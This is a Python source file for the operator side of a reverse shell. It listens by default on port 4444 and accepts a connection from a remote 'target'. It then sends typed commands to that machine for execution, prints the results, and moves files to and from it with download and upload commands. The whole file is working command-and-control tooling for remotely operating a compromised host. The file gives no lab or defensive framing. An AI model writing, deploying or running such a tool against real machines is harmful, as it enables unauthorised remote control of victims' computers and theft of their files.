import socket
import json
import subprocess
import os

ipInput = input("Enter the IP address to listen on (standard: 0.0.0.0): ")
ip = ipInput if ipInput else '0.0.0.0'

portInput = input("Enter the port number to listen on (standard: 4444): ")
port = int(portInput) if portInput else 4444

socketConnection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

socketConnection.bind((ip, port))
socketConnection.listen(5)
print(f"Listening for incoming connections on {ip}:{port}...")

clientSocket, clientAddress = socketConnection.accept()
print(f"Connection established with {clientAddress}")

def reliableSend(data):
    jsonData = json.dumps(data)
    clientSocket.send(jsonData.encode())

def reliableRecv():
    data = ''
    while True:
        try:
            data = data + clientSocket.recv(1024).decode().rstrip()
            return json.loads(data)
        except ValueError:
            continue

def downloadFile(fileName):
    with open(fileName, 'wb') as file:
        clientSocket.settimeout(1)
        chunk = clientSocket.recv(1024)
        while chunk:
            file.write(chunk)
            try:
                chunk = clientSocket.recv(1024)
            except socket.timeout as e:
                break   
    clientSocket.settimeout(None)

def uploadFile(fileName):
    with open(fileName, 'rb') as file:
        clientSocket.settimeout(1)
        chunk = file.read(1024)
        while chunk:
            clientSocket.send(chunk)
            try:
                chunk = file.read(1024)
            except socket.timeout as e:
                break
    clientSocket.settimeout(None)

def targetCommunication():
    while True:
        command = input("*shell~%s: " % str(clientAddress))

        # Execute commands locally on the server
        if command.lower().startswith("server "):
            server_command = command[7:]

            if server_command.lower() == "exit":
                break
            elif server_command.lower() == "clear":
                subprocess.run("clear", shell=True)
            elif server_command[:3].lower() == 'cd ':
                try:
                    os.chdir(server_command[3:].strip())
                    print(f"Server directory changed to: {os.getcwd()}")
                except OSError as e:
                    print(f"Error changing directory: {e}")
            else:
                result = subprocess.run(
                    server_command,
                    shell=True,
                    capture_output=True,
                    text=True
                )

                print(result.stdout, end="")
                if result.stderr:
                    print(result.stderr, end="")

            continue

        # Execute commands on the client
        reliableSend(command)
        if command.lower() == 'exit':
            break
        elif command[:3].lower() == 'cd ':
            pass
        elif command.lower() == 'clear':
            subprocess.run('clear', shell=True)
        elif command[:8].lower() == 'download':
            fileName = command[9:]
            downloadFile(fileName)
        elif command[:6].lower() == 'upload':
            fileName = command[7:]
            uploadFile(fileName)
        else:
            result = reliableRecv()
            print(result)

targetCommunication()